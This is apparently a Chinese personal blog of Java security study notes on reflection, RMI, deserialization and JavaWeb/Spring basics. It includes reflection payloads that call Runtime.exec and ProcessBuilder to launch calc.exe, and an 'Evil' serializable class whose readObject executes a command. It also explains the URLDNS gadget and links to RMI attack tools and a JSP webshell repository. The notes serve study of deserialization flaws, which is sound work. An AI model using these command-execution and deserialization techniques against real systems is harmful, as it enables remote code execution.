---
title: "Java 安全学习"
description: "Java 安全学习笔记：反射、RMI、反序列化、JWT 鉴权与 Spring Boot 项目审计等内容。"
pubDatetime: 2024-11-20T00:00:00+08:00
tags:
  - Java
  - 安全
  - 代码审计
draft: false
hideEditPost: true
---

```c++
学算法要学c++,学开发后端要学go，学爬虫要学python，学审计全都要学，我真的要哭死了，我不想学新的语言了
```

java简介第一个java程序



pom.xml需要有如下依赖才可以解析jsp



![image-20241023183807198](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241023183807198.png?imageMogr2/format/webp)



```c++
学习还是记一下笔记比较好，尤其是现在学的很杂，不记下来学了相当于没学。
    
    2026.12.5 review hh实际上记下来了也相当于没学，忘光光了哈哈。
```

## From Java 安全漫谈 -phith0n

```
学自p神知识星球
```


### 反射

在 Java 中，反射机制是指在运行状态中，对于任意一个类，都能够知道这个类的所有属性和方法；对于任意一个对象，都能够调用它的任意一个方法和属性。这种动态获取信息以及动态调用对象方法的功能称为 Java 语言的反射机制。

三种获取类的方法

```c++
obj.getClass() 如果上下⽂文中存在某个类的实例例来获取它的类
Test.class 如果你已经加载了了某个类，只是想获取到它的java.lang.Class 对象，那么就直接拿它的class 属性即可。这个⽅方法其实不不属于反射。
Class.forName 如果你知道某个类的名字，想获取到这个类，就可以使⽤用forName 来获取

```

Java 反射机制允许程序在运行时动态地获取类的信息、访问对象的属性、调用对象的方法等。以下是 Java 反射机制常见的代码语法：

**一、获取类对象**

ClassLoader.getSystemClassLoader().loadClass("java.lang.Runtime") From LandGrey

1. 通过类名获取

```j
Class<?> clazz = Class.forName("全限定类名");
```

例如：

```java
Class<?> personClass = Class.forName("com.example.Person");
```

1. 通过对象获取

```java
Class<?> clazz = object.getClass();
```

例如：

```java
Person person = new Person();
Class<?> clazz = person.getClass();
```

1. 直接通过类获取

```java
Class<Person> clazz = Person.class;
```

**二、获取构造方法**

1. 获取所有公共构造方法

```java
Constructor<?>[] constructors = clazz.getConstructors();
```

```c++
public class Person {
    private String name;
    private int age;

    public Person() {
    }

    public Person(String name) {
        this.name = name;
    }

    public Person(int age) {
        this.age = age;
    }
}
```

```c++
Class<Person> clazz = Person.class;
Constructor<?>[] constructors = clazz.getConstructors();
for (Constructor<?> constructor : constructors) {
    System.out.println(constructor);
}
```

```c++
public com.example.Person()
public com.example.Person(java.lang.String)
public com.example.Person(int)
```



1. 获取指定参数类型的公共构造方法

```java
Constructor<?> constructor = clazz.getConstructor(paramTypes);
```

```java
public class Person {
    private String name;
    private int age;

    public Person() {
    }

    public Person(String name) {
        this.name = name;
    }

    public Person(int age) {
        this.age = age;
    }
}
```

如果我们想要通过反射获取`Person`类的所有公共构造方法，可以这样写代码：



例如获取一个接受字符串参数的构造方法：

```java
Constructor<Person> constructor = Person.class.getConstructor(String.class);
```

```java
Constructor<?>[] constructors = clazz.getDeclaredConstructors();
```

**三、创建对象**

1. 使用公共构造方法创建对象



```java
Constructor<?> constructor = clazz.getConstructor();
Object obj = constructor.newInstance();
```

1. 使用带参数的构造方法创建对象



```java
Constructor<?> constructor = clazz.getConstructor(paramTypes);
Object obj = constructor.newInstance(params);
```

例如：

```java
Constructor<Person> constructor = Person.class.getConstructor(String.class);
Person person = constructor.newInstance("张三");
```

**四、获取方法**

1. 获取所有公共方法

```java
Method[] methods = clazz.getMethods();
```

1. 获取指定名称和参数类型的公共方法

```java
Method method = clazz.getMethod(methodName, paramTypes);
```

例如获取一个名为`setName`，接受一个字符串参数的方法：

```java
Method setNameMethod = Person.class.getMethod("setName", String.class);
```

1. 获取所有方法（包括私有方法）

```java
Method[] methods = clazz.getDeclaredMethods();
```

**五、调用方法**

1. 调用无参数的公共方法

```java
Method method = clazz.getMethod(methodName);
method.invoke(obj);
```

1. 调用带参数的公共方法

```java
Method method = clazz.getMethod(methodName, paramTypes);
method.invoke(obj, params);
```

例如：

```java
Method setNameMethod = Person.class.getMethod("setName", String.class);
setNameMethod.invoke(person, "李四");
```

**六、获取字段（属性）**

1. 获取所有公共字段

```java
Field[] fields = clazz.getFields();
```

1. 获取指定名称的公共字段

```java
Field field = clazz.getField(fieldName);
```

例如获取名为`age`的公共字段：

```java
Field ageField = Person.class.getField("age");
```

1. 获取所有字段（包括私有字段）

```java
Field[] fields = clazz.getDeclaredFields();
```

**七、访问字段的值和设置字段的值**

1. 访问公共字段的值

```java
Field field = clazz.getField(fieldName);
Object value = field.get(obj);
```

1. 设置公共字段的值

```java
Field field = clazz.getField(fieldName);
field.set(obj, newValue);
```

1. 访问私有字段的值

```java
Field field = clazz.getDeclaredField(fieldName);
field.setAccessible(true);
Object value = field.get(obj);
```

1. 设置私有字段的值

```java
Field field = clazz.getDeclaredField(fieldName);
field.setAccessible(true);
field.set(obj, newValue);
```

例如：

```java
public class Person {
    private String name;
    private int age;

    public Person() {
    }

    public Person(String name, int age) {
        this.name = name;
        this.age = age;
    }

    public void setName(String name) {
        this.name = name;
    }

    public String getName() {
        return name;
    }

    public int getAge() {
        return age;
    }
}
```

以下是使用反射调用私有构造方法和访问私有字段的示例：

```java
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;

public class ReflectionExample {
    public static void main(String[] args) throws Exception {
        Class<Person> clazz = Person.class;

        // 使用私有构造方法创建对象
        Constructor<Person> privateConstructor = clazz.getDeclaredConstructor(String.class, int.class);
        privateConstructor.setAccessible(true);
        Person person = privateConstructor.newInstance("王五", 25);

        // 访问私有字段
        Field nameField = clazz.getDeclaredField("name");
        nameField.setAccessible(true);
        System.out.println("Name: " + nameField.get(person));

        Field ageField = clazz.getDeclaredField("age");
        ageField.setAccessible(true);
        System.out.println("Age: " + ageField.get(person));
    }
}
```

反射机制虽然强大，但也应谨慎使用，特别是在访问私有成员时，可能会破坏封装性，并且可能会导致一些不可预测的问题。同时，过度使用反射可能会影响性能。

![image-20241126204657379](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241126204657379.png?imageMogr2/format/webp)

首先调⽤用的是static {}，其次是{}，最后是构造函数

 Class.forName(className) // 等于 Class.forName(className, true, currentLoader)的封装，

当执行Class.forName(className) 时候，第二个初始选项true为的时候会执行类的初始化，这里指的是static{}函数，并非构造函数。

![image-20241126205144910](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241126205144910.png?imageMogr2/format/webp)

![image-20241126205210554](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241126205210554.png?imageMogr2/format/webp)



![image-20241126210452950](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241126210452950.png?imageMogr2/format/webp)



![image-20241126210508203](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241126210508203.png?imageMogr2/format/webp)

```c++

public class Main {
    public static void main(String[] args) throws Exception {
        Class clazz = Class.forName("java.lang.Runtime"); //使用反射机制加载类
        clazz.getMethod("exec", String.class).invoke(clazz.getMethod("getRuntime").invoke(null),"calc.exe");
        //exec方法.invoke(实例,exec方法的参数) 其中实例由于Runtime为工厂模式或者单例模式不能直接用clazz.newInstance()方式获取
    }
}
```



在 Java 反射机制中，`getConstructor()`方法用于获取指定参数类型的公共构造方法。以下是关于`getConstructor()`方法的详细介绍：

**一、方法签名**

```
public Constructor<T> getConstructor(Class<?>... parameterTypes)
```

该方法返回一个`Constructor`对象，它代表了一个类的特定公共构造方法，通过传入参数类型来确定具体的构造方法。

**二、使用步骤**

1. **导入必要的类**



```java
import java.lang.reflect.Constructor;
```

1. **获取构造方法**
   假设我们有一个名为`Person`的类，具有不同的构造方法。



```java
class Person {
    private String name;
    private int age;

    public Person() {
    }

    public Person(String name) {
        this.name = name;
    }

    public Person(String name, int age) {
        this.name = name;
        this.age = age;
    }
}
```

可以通过以下方式获取特定的构造方法：



```java
try {
    // 获取无参构造方法
    Constructor<Person> constructor1 = Person.class.getConstructor();
    // 获取一个参数的构造方法
    Constructor<Person> constructor2 = Person.class.getConstructor(String.class);
    // 获取两个参数的构造方法
    Constructor<Person> constructor3 = Person.class.getConstructor(String.class, int.class);
} catch (NoSuchMethodException e) {
    e.printStackTrace();
}
```



```java
try {
    // 使用无参构造方法创建对象
    Person person1 = constructor1.newInstance();
    // 使用一个参数的构造方法创建对象
    Person person2 = constructor2.newInstance("Alice");
    // 使用两个参数的构造方法创建对象
    Person person3 = constructor3.newInstance("Bob", 30);
} catch (Exception e) {
    e.printStackTrace();
}
```

**三、注意事项**

1. `getConstructor()`方法只能获取公共的构造方法，如果要获取非公共的构造方法，可以使用`getDeclaredConstructor()`方法。
2. 如果指定的构造方法不存在，会抛出`NoSuchMethodException`异常。
3. 在使用`Constructor`的`newInstance()`方法创建对象时，如果构造方法的执行过程中发生异常，会被包装成`InvocationTargetException`抛出，可以通过获取其`targetException`属性来获取实际的异常。



![image-20241126211711318](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241126211711318.png?imageMogr2/format/webp)



```c++
import java.util.Arrays;
import java.util.List;

public class Main {
    public static void main(String[] args) throws Exception {
        Class clazz = Class.forName("java.lang.ProcessBuilder");
        ((ProcessBuilder)clazz.getConstructor(List.class).newInstance(Arrays.asList("calc.exe"))).start();
     	//类名.获取构造方法.创建实例 强制实例为对象后执行start
        clazz.getMethod("start").invoke(clazz.getConstructor(List.class).newInstance(Arrays.asList("notepad.exe")));
    }
}
```

![image-20241126212342720](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241126212342720.png?imageMogr2/format/webp)



在调用 newInstance 的时候，因为这个函数本身接收的是一个可变长参数，我们传给 ProcessBuilder 的也是一个可变长参数，二者叠加为一个二维数组，所以整个Payload如下





```c++
import java.util.Arrays;
import java.util.List;

public class Main {
    public static void main(String[] args) throws Exception {
        Class clazz = Class.forName("java.lang.ProcessBuilder");
        ((ProcessBuilder)clazz.getConstructor(String[].class).newInstance(new String[][]{{"calc.exe"}})).start();
    }
}
```





获取类的私有方法



```c++
 Class clazz = Class.forName("java.lang.Runtime");
 Constructor m = clazz.getDeclaredConstructor(); //获取私有的无参构造方法。
 m.setAccessible(true);
 clazz.getMethod("exec", String.class).invoke(m.newInstance(), "calc.exe");

```





### RMI

```c++
RMI全称是Remote Method Invocation，远程⽅方法调⽤用。从这个名字就可以看出，他的⽬目标和RPC其实
是类似的，是让某个Java虚拟机上的对象调⽤用另⼀一个Java虚拟机中对象上的⽅方法，只不不过RMI是Java独
有的⼀一种机制
```





在 Java 中，接口（interface）是一种抽象类型，它定义了一组方法签名，而不提供方法的具体实现。使用接口可以实现多态性、降低代码耦合度等目的。

**一、接口的定义**

接口使用`interface`关键字来定义，例如：

```java
public interface MyInterface {
    void method1();
    int method2();
}
```

这个接口定义了两个方法`method1`和`method2`，但没有提供具体的实现。

**二、实现接口（implements）**

一个类可以使用`implements`关键字来实现一个或多个接口，实现接口的类必须提供接口中所有方法的具体实现。例如：

```java
public class MyClass implements MyInterface {
    @Override
    public void method1() {
        System.out.println("Implementing method1");
    }

    @Override
    public int method2() {
        return 42;
    }
}
```

在这个例子中，`MyClass`实现了`MyInterface`接口，所以它必须提供`method1`和`method2`的具体实现。

**三、接口的作用**

1. **多态性**：可以使用接口类型的引用来引用实现该接口的任何类的对象。这使得代码更加灵活，可以在运行时根据实际对象的类型来调用不同的实现方法。

```java
MyInterface obj = new MyClass();
obj.method1();
```

1. **降低耦合度**：接口定义了一种契约，使得不同的类可以遵循相同的规范进行交互，而不需要了解彼此的具体实现。这样可以提高代码的可维护性和可扩展性。
2. **支持多重继承**：在 Java 中，类只能继承一个父类，但可以实现多个接口。这为代码的设计提供了更多的灵活性。

```java
public interface InterfaceA {
    void methodA();
}

public interface InterfaceB {
    void methodB();
}

public class MyComplexClass implements InterfaceA, InterfaceB {
    @Override
    public void methodA() {
        System.out.println("Implementing methodA");
    }

    @Override
    public void methodB() {
        System.out.println("Implementing methodB");
    }
}
```

在这个例子中，`MyComplexClass`实现了两个接口`InterfaceA`和`InterfaceB`，从而具有了两个接口中定义的方法。



RMI Server

```c++
 package org.vulhub.RMI;
 import java.rmi.Naming;
 import java.rmi.Remote;
 import java.rmi.RemoteException;
 import java.rmi.registry.LocateRegistry;
 import java.rmi.registry.Registry;
 import java.rmi.server.UnicastRemoteObject;
 public class RMIServer {
 public interface IRemoteHelloWorld extends Remote {
 public String hello() throws RemoteException;
    }
 public class RemoteHelloWorld extends UnicastRemoteObject implements 
IRemoteHelloWorld {
 protected RemoteHelloWorld() throws RemoteException {
 super();
        }
    }
 public String hello() throws RemoteException {
 System.out.println("call from");
 return "Hello world";
        }
 private void start() throws Exception {
 RemoteHelloWorld h = new RemoteHelloWorld();
 LocateRegistry.createRegistry(1099);
 Naming.rebind("rmi://127.0.0.1:1099/Hello", h);
    }
 public static void main(String[] args) throws Exception {
 new RMIServer().start();
    }
 }
```

RMI Client



```c++
 package org.vulhub.Train;
 import org.vulhub.RMI.RMIServer;
 import java.rmi.Naming;
 import java.rmi.NotBoundException;
 import java.rmi.RemoteException;
 public class TrainMain {
 public static void main(String[] args) throws Exception {
 RMIServer.IRemoteHelloWorld hello = (RMIServer.IRemoteHelloWorld) 
Naming.lookup("rmi://192.168.135.142:1099/Hello"); 
     //这里实上Naming.lookup("rmi://192.168.135.142:1099/Hello")返回的是绑定的RemoteHelloWorld对象，转换为接口对象类型调用对应的接口方法，用到了接口的多态。
 String ret = hello.hello();
 System.out.println( ret);
    }
 }
```

本地向指定端口建立tcp连接，寻找Hello对应的对象对应call的数据包，服务器返回对象的服务器另外一个端口地址（序列化数据），本地访问另外一个端口进行对象的调用。Registry相当于存储对象的网关，为客户端指明存储对象的地址。

补充下returnData的序列化数据包



细细阅读数据包我们会发现，在“ReturnData”这个包中，返回了了⽬目标的IP地址192.168.135.142，其 后跟的⼀一个字节\x00\x00\x83\xE9，刚好就是整数33769的⽹网络序列列



```c++
0030   .. .. .. .. .. .. .. ac ed 00 05 77 0f 01 18 35   ......Q....w...5
 0040   cf d9 00 00 01 6c 39 4f ec 84 80 08 73 7d 00 00   .....l9O....s}..
 0050   00 02 00 0f 6a 61 76 61 2e 72 6d 69 2e 52 65 6d   ....java.rmi.Rem
 0060   6f 74 65 00 2a 6f 72 67 2e 76 75 6c 68 75 62 2e   ote.*org.vulhub.
 0070   52 4d 49 2e 52 4d 49 53 65 72 76 65 72 24 49 52   RMI.RMIServer$IR
 0080   65 6d 6f 74 65 48 65 6c 6c 6f 57 6f 72 6c 64 70   emoteHelloWorldp
 0090   78 72 00 17 6a 61 76 61 2e 6c 61 6e 67 2e 72 65   xr..java.lang.re
 00a0   66 6c 65 63 74 2e 50 72 6f 78 79 e1 27 da 20 cc   flect.Proxy.'. .
 00b0   10 43 cb 02 00 01 4c 00 01 68 74 00 25 4c 6a 61   .C....L..ht.%Lja
 00c0   76 61 2f 6c 61 6e 67 2f 72 65 66 6c 65 63 74 2f   va/lang/reflect/
 00d0   49 6e 76 6f 63 61 74 69 6f 6e 48 61 6e 64 6c 65   InvocationHandle
 00e0   72 3b 70 78 70 73 72 00 2d 6a 61 76 61 2e 72 6d   r;pxpsr.-java.rm
 00f0   69 2e 73 65 72 76 65 72 2e 52 65 6d 6f 74 65 4f   i.server.RemoteO
 0100   62 6a 65 63 74 49 6e 76 6f 63 61 74 69 6f 6e 48   bjectInvocationH
 0110   61 6e 64 6c 65 72 00 00 00 00 00 00 00 02 02 00   andler..........
 0120   00 70 78 72 00 1c 6a 61 76 61 2e 72 6d 69 2e 73   .pxr..java.rmi.s
 0130   65 72 76 65 72 2e 52 65 6d 6f 74 65 4f 62 6a 65   erver.RemoteObje
 0140   63 74 d3 61 b4 91 0c 61 33 1e 03 00 00 70 78 70   ct.a...a3....pxp
 0150   77 38 00 0a 55 6e 69 63 61 73 74 52 65 66 00 0f   w8..UnicastRef..
 0160   31 39 32 2e 31 36 38 2e 31 33 35 2e 31 34 32 00   192.168.135.142.
 0170   00 83 e9 1b 78 c2 0b 23 a0 69 c0 18 35 cf d9 00   ....x..#.i..5...
 0180   00 01 6c 39 4f ec 84 80 01 01 78                  ..l9O.....x
```

其实这段数据流中从 \xAC\xED 开始往后就是Java序列列化数据了了，IP和端⼝口只是这个对象的⼀一部分罢





![image-20241127094612900](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241127094612900.png?imageMogr2/format/webp)



攻击面，1.尝试修改远程服务对象

 

```c++
 RemoteHelloWorld h = new RemoteHelloWorld();
 Naming.rebind("rmi://192.168.135.142:1099/Hello", h);
```

只有来源是localhost才可以调用rebind bind方法。

2. 遍历服务对象列表



```c++
 String[] s = Naming.list("rmi://192.168.135.142:1099")

     https://github.com/NickstaDB/BaRMIe
```



存在危险方法就可以调用。

剩下codebase和数据包分析具体见文档。



### 反序列化



```c++
 package org.vulhub.Ser;
 import java.io.IOException;
 public class Person implements java.io.Serializable {
    public String name;
    public int age;
    Person(String name, int age) {
        this.name = name;
        this.age = age;
    }
    private void writeObject(java.io.ObjectOutputStream s) throws 
IOException {
        s.defaultWriteObject();
        s.writeObject("This is a object");
    }
    private void readObject(java.io.ObjectInputStream s)
            throws IOException, ClassNotFoundException {
        s.defaultReadObject();
        String message = (String) s.readObject();
        System.out.println(message);
    }
 }
```

```c++
可见，我这里在执行完默认的s.defaultWriteObject()后，我向stream里写入了一个字符串This is a object。我们用上一章讲的工具SerializationDumper查看此时生成的序列化数据：
```



Python反序列化  

Python反序列化和Java、PHP有个显著的区别，就是Python的反序列化过程实际上是在执行一个基于 栈的虚拟机。我们可以向栈上增、删对象，也可以执行一些指令，比如函数的执行等，甚至可以用这个 虚拟机执行一个完整的应用程序。 所以，Python的反序列化可以立即导致任意函数、命令执行漏洞，与需要gadget的PHP和Java相比更加 危险。 有关于Python反序列化的一些有趣的操作，可以参考我的另一篇文章《 Code-Breaking中的两个 Python沙箱》，我这里就不再赘述了。 总结一下，从危害上来看，Python的反序列化危害是最大的；从应用广度上来看，Java的反序列化是最 常被用到的；从反序列化的原理上来看，PHP和Java是类似又不尽相同的。后文我将从一个非常简单的 Gadget，即URLDNS入手，带大家深入理解反序列化漏洞的美妙



Urldns链子



[Java反序列化 — URLDNS利用链分析 - 先知社区](https://xz.aliyun.com/t/9417?time__1311=n4%2BxnD0Du0eCqAKG%3DD%2Finv4YwQzDgAmGoD#toc-0)



序列化



```c++
import java.io.FileOutputStream;
import java.io.ObjectOutputStream;

public class SerializationExample {
    public static void main(String[] args) {
        try {
            Person person = new Person("Alice", 30);
            FileOutputStream fileOut = new FileOutputStream("person.ser");
            ObjectOutputStream out = new ObjectOutputStream(fileOut);
            out.writeObject(person);
            out.close();
            fileOut.close();
            System.out.println("Serialized data is saved in person.ser");
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

反序列化

```c++
import java.io.FileInputStream;
import java.io.ObjectInputStream;

public class DeserializationExample {
    public static void main(String[] args) {
        try {
            FileInputStream fileIn = new FileInputStream("person.ser");
            ObjectInputStream in = new ObjectInputStream(fileIn);
            Person person = (Person) in.readObject();
            in.close();
            fileIn.close();
            System.out.println("Deserialized Person: Name = " + person.getName() + ", Age = " + person.getAge());
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```



恶意类

Main.java

```c++
package EvilSerializtion;

import java.io.ByteArrayOutputStream;
import java.io.ByteArrayInputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;

public class Main {
    public static void main(String[] args) throws Exception {

        Evil evil = new Evil();
        evil.cmd = "calc.exe";

        byte[] serializeData = serialize(evil);
        unserialize(serializeData); //最终触发Evil.readObject()触发命令执行
    }

    public static byte[] serialize(final Object obj) throws Exception {
        ByteArrayOutputStream btout = new ByteArrayOutputStream();
        ObjectOutputStream objOut = new ObjectOutputStream(btout);
        objOut.writeObject(obj);
        return btout.toByteArray();
    }

    public static Object unserialize(final byte[] serialized) throws Exception {
        ByteArrayInputStream btin = new ByteArrayInputStream(serialized);
        ObjectInputStream objIn = new ObjectInputStream(btin);
        return objIn.readObject();
    }

}
```

Evil.java

```c++
package EvilSerializtion;

import java.io.*;

public class Evil implements Serializable{ // implements标记可以被序列化
    public String cmd;

    private void readObject(java.io.ObjectInputStream stream) throws Exception{
        stream.defaultReadObject();
        Runtime.getRuntime().exec(cmd); //具体的根据对象属性的反序列化链子被简化为此
    }
}
```



URLDns原理



```c++
java.util.HashMap 重写了 readObject, 在反序列化时会调用 hash 函数计算 key 的 hashCode.而 java.net.URL 的 hashCode 在计算时会调用 getHostAddress 来解析域名, 从而发出 DNS 请求.
```



## 练石计划

```
学自java安全炼石计划知识星球
```



### java基础

1 第一篇【 Java安全必知必会基础】 Java基础环境搭建之Windows（上）.pdf

讲解 jdk maven 等基础概念。



2.讲了linux上java运行服务器的搭建

[2 第二篇【 Java安全必知必会基础】Java基础环境搭建之Ubuntu（下）.pdf](file:///D:/bc/2 第二篇【 Java安全必知必会基础】Java基础环境搭建之Ubuntu（下）.pdf)



3 第三篇【 Java安全必知必会基础】JavaWeb基础（一）Servlet以及过滤器、监听器和拦截器.pdf



tomact服务器配置，servlet配置，servlet编写,fliter编写

tomcat servlet查找路由的时候应该是先在web.xml查找，之后以webapps为根目录进行查找



[4 第四篇【 Java安全必知必会基础】JavaWeb基础（二）JSP基础 (1).pdf](file:///D:/bc/4 第四篇【 Java安全必知必会基础】JavaWeb基础（二）JSP基础 (1).pdf)





在 Servlet 中，`doGet()`和`doPost()`方法主要用于处理特定类型的 HTTP 请求（GET 和 POST 请求），而`service()`方法也可以处理请求，并且它能处理所有类型的 HTTP 请求。

**一、`service()`方法的作用**

1. 统一入口
   - `service()`方法是 Servlet 的核心方法之一，它是处理客户端请求的入口点。无论客户端发送的是 GET、POST、PUT、DELETE 等何种 HTTP 请求方法，请求首先都会进入到`service()`方法。
2. 分发请求
   - `service()`方法根据请求的类型自动调用相应的`doXXX()`方法来处理请求。例如，如果是 GET 请求，`service()`方法会调用`doGet()`方法；如果是 POST 请求，会调用`doPost()`方法。

**二、`doGet()`和`doPost()`方法的特定用途**

1. 处理特定请求类型
   - `doGet()`方法专门用于处理 HTTP GET 请求。GET 请求通常用于获取资源，比如在浏览器中输入网址访问一个页面。
   - `doPost()`方法用于处理 HTTP POST 请求。POST 请求通常用于提交数据，比如在表单中提交用户输入的数据。
2. 实现特定业务逻辑
   - 开发人员可以根据不同的请求类型在`doGet()`和`doPost()`方法中实现不同的业务逻辑。例如，`doGet()`方法可以返回一个页面的内容，而`doPost()`方法可以处理用户提交的数据并保存到数据库。

**三、示例说明**

以下是一个简单的 Servlet 示例，展示了`service()`、`doGet()`和`doPost()`方法的使用：

```java
import javax.servlet.ServletException;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.IOException;
import java.io.PrintWriter;

public class MyServlet extends HttpServlet {

    @Override
    protected void service(HttpServletRequest request, HttpServletResponse response) throws ServletException, IOException {
        System.out.println("service method called.");
        super.service(request, response);
    }

    @Override
    protected void doGet(HttpServletRequest request, HttpServletResponse response) throws ServletException, IOException {
        System.out.println("doGet method called.");
        response.setContentType("text/html");
        PrintWriter out = response.getWriter();
        out.println("<html><body>");
        out.println("This is a response from doGet method.");
        out.println("</body></html>");
    }

    @Override
    protected void doPost(HttpServletRequest request, HttpServletResponse response) throws ServletException, IOException {
        System.out.println("doPost method called.");
        response.setContentType("text/html");
        PrintWriter out = response.getWriter();
        out.println("<html><body>");
        out.println("This is a response from doPost method.");
        out.println("</body></html>");
    }
}
```

在这个例子中：

- 当客户端发送 GET 请求时，`doGet()`方法被调用，同时`service()`方法也会在`doGet()`方法之前被调用。
- 当客户端发送 POST 请求时，`doPost()`方法被调用，同样`service()`方法也会先被调用。

综上所述，`service()`方法可以处理请求，并且它会根据请求的类型自动调用相应的`doXXX()`方法。`doGet()`和`doPost()`方法则专门用于处理特定类型的请求，开发人员可以在这些方法中实现具体的业务逻辑。





```c++
https://github.com/czwbig/Tmall_JavaEE
```

简单看了这套系统。

Filter处理-Servlet处理，有路由分发的过程，不是所有链接都定义在web.xml中，而是有路由分发的操作



https://github.com/czwbig/Tmall_JavaEE 这个项目本地跑起来调试有点麻烦，有空再看下



有空再好好看下找个系统。





[4 第四篇【 Java安全必知必会基础】JavaWeb基础（二）JSP基础.pdf](file:///D:/bc/4 第四篇【 Java安全必知必会基础】JavaWeb基础（二）JSP基础.pdf)



```c++
<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%
    System.out.println("第一种代码格式");



%>

<jsp:scriptlet>
    System.out.println("第二种码格式");
</jsp:scriptlet>

```

两种代码执行格式，但是这里不会在页面输出，而是在系统控制台中显示输出。





```c++
List<Student> list = new StuDaoImpl().findAll();         // 4、将学生集合存储到作用域中 

request.getSession().setAttribute("list",list);

其中 request.getSession().setAttribute("list",list); 这条语句什么意思
```



```c++
	<c:forEach items="${sessionScope.list }" var="stu">
	
		<c:if test=""></c:if>
		<tr align="center">
			<td>${stu.id }</td>
			<td>${stu.name }</td>
			<td>${stu.age }</td>
			<td>${stu.gender }</td>
			<td>${stu.address }</td>
			<td><a href="#">更新</a>   <a href="#">删除</a></td>
		</tr>
	</c:forEach>
</table>
```

以下是对`request.getSession().setAttribute("list", list);`这条语句的解释：

**一、整体结构分析**

这条语句可以分为以下几个部分逐步理解：

1. `request.getSession()`：
   - 首先，`request`通常是代表客户端的请求对象。通过这个请求对象可以获取与当前请求相关的会话（session）。
   - `getSession()`方法用于获取当前请求的会话对象。如果当前请求没有与之关联的会话，则会创建一个新的会话。会话是在服务器端用于跟踪和存储与特定客户端相关的信息的一种机制。
2. `.setAttribute("list", list)`：
   - `setAttribute()`是会话对象的一个方法。
   - 它接受两个参数，第一个参数是一个字符串（在这个例子中是 "list"），作为存储在会话中的属性名；第二个参数是要存储的值（在这个例子中是`list`，即前面创建的`List<Student>`类型的集合）。

**二、作用解释**

这条语句的作用是将名为`list`的`List<Student>`集合存储到当前用户的会话（session）中，以便在后续的请求处理过程中可以在不同的页面或请求之间共享和访问这个学生集合。

例如，在一个基于 Java 的 Web 应用中，可能有多个页面需要显示学生信息。通过将学生集合存储在会话中，当用户从一个页面导航到另一个页面时，可以从会话中获取这个学生集合，而不必每次都重新从数据库中查询学生数据，从而提高了应用的性能和用户体验。

假设在一个学生管理系统中，用户在一个页面上查询了所有学生的信息，然后导航到另一个页面查看某个特定学生的详细信息。在第一个页面查询到的学生集合可以通过上述语句存储在会话中，在第二个页面可以从会话中获取这个集合，以便在需要时进行展示或其他操作。



看了这篇文章中的代码

[JavaWeb ——servlet学习11之jsp小案例_jsp 课外拓展训练11-CSDN博客](https://blog.csdn.net/u011486491/article/details/103710087)



```c++
conn = JDBCUtil.getConn();
         
         String sql = "select * from students where sname=? and password=?";
         
         //2. 创建ps对象
         ps = conn.prepareStatement(sql);
         ps.setString(1, userName);
         ps.setString(2, password);
         
         //3. 开始执行。
         rs = ps.executeQuery();
         
         //如果能够成功移到下一条记录，那么表明有这个用户。 
         return rs.next();

```

```c++
这里是没有sql注入的，会对'进行转义，但是%不会转义，配合like语句可能会产生一些意向不到的结果，后面可以注意下。
```



​	

		<c:forEach items="${sessionScope.list }" var="stu">
		
			<c:if test=""></c:if>
			<tr align="center">
				<td>${stu.id }</td>
				<td>${stu.name }</td>
				<td>${stu.age }</td>
				<td>${stu.gender }</td>
				<td>${stu.address }</td>
				<td><a href="#">更新</a>   <a href="#">删除</a></td>
			</tr>
		</c:forEach>
	</table>

[从Jenkins RCE看Groovy代码注入 - 先知社区](https://xz.aliyun.com/t/8231?time__1311=n4%2BxnD0Dc7eYuxmqGNnmDUxQwIii8D9BrDGupD#toc-5)

这种形式

```c++
${}的东西好多，后面好好看下这篇文章
[从Jenkins RCE看Groovy代码注入 - 先知社区](https://xz.aliyun.com/t/8231?time__1311=n4%2BxnD0Dc7eYuxmqGNnmDUxQwIii8D9BrDGupD#toc-5)
```





jsp大马



是 https://github.com/theralfbrown/WebShell 2/tree/master/jsp 这



[5 第五篇【 Java安全必知必会基础】JavaWeb基础（三）Spring和SpringMVC.pdf](file:///D:/bc/5 第五篇【 Java安全必知必会基础】JavaWeb基础（三）Spring和SpringMVC.pdf)



对于依赖注入的一些解释例子





[豆包 - 字节跳动旗下 AI 智能助手](https://www.doubao.com/chat/collection/382956635257602?type=Thread)



[Spring,Spring MVC及Spring Boot区别 - 简书](https://www.jianshu.com/p/42620a0a2c33)



有手搓spring的[code4craft/tiny-spring: A tiny IoC container refer to Spring.](https://github.com/code4craft/tiny-spring)





```c++
Book book = applicationContext.getBean("book", Book.class); 这里的"book"我知道是bean的id，后面的Book.class是必须要写的吗
在applicationContext.getBean("book", Book.class)中，后面的Book.class不是必须要写的，但在某些情况下写上它会有好处。
一、不写Book.class的情况
如果不写Book.class，返回值将是Object类型。然后需要手动进行类型转换才能将其转换为具体的Book类型。例如：
java
复制
Object bean = applicationContext.getBean("book");
Book book = (Book) bean;
这种方式存在一定的风险，如果容器中根据给定的id找到的 bean 不是Book类型，在运行时进行类型转换时会抛出ClassCastException异常。
二、写上Book.class的好处
类型安全
明确指定了期望获取的 bean 的类型，在编译阶段就可以进行类型检查。如果容器中找不到对应类型的 bean，或者类型不匹配，在编译时就会报错，而不是在运行时抛出异常，这样可以更早地发现问题。
提高代码的可读性和可维护性
其他开发人员在阅读代码时，可以很清楚地知道通过这个方法调用获取的 bean 的具体类型，无需再去猜测或查看其他部分的代码来确定返回值的类型。
综上所述，写上Book.class可以提高代码的安全性和可读性，但不是必须的。如果对类型安全要求较高或者希望提高代码的可维护性，建议写上具体的类型参数。

```

​                                                                                                    

​                                                       

```c++
https://github.com/impxiahuaxian/zaixianjiaoyu
```



​                                                

```c++
